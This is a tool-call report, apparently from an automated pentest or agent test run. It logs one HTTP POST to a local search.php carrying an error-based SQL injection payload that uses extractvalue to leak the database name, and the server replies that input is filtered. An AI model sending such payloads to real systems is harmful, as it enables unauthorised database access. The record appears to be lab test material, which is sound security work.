# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-1
- **Identifier**: sqli_error_extractvalue_search
- **Call ID**: 3JWqa0zAPcxKeqlsiFWxZc89m9n

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: POST
post-params: 'username='' AND extractvalue(1,concat(0x7e,(SELECT database()),0x7e))-- '
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:8080/search.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:8080/search.php)
[info] request packet (343 bytes):
POST /search.php HTTP/1.1
Host: 127.0.0.1:8080
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Length: 94
Content-Type: application/x-www-form-urlencoded

username=%27+AND+extractvalue%281%2Cconcat%280x7e%2C%28SELECT+database%28%29%29%2C0x7e%29%29--
[info] remote 127.0.0.1:8080 is open
[info] dns: 79ns, connect: 164.696µs, server: 5.036976ms, total: 5.585089ms
[info] response: HTTP/1.1 200 OK (body size: 77)
[info] request packet [size:343] saved to /home/djx/yakit-projects/temp/http-request-1463258414.txt
[info] response packet [size:274] saved to /home/djx/yakit-projects/temp/http-response-93554942.txt
[info] response packet (274 bytes):
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 03:07:11 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 77

You are connected successfully!<br/> <strong>some item is filtered! </strong>
``````````

## STDERR

(empty)
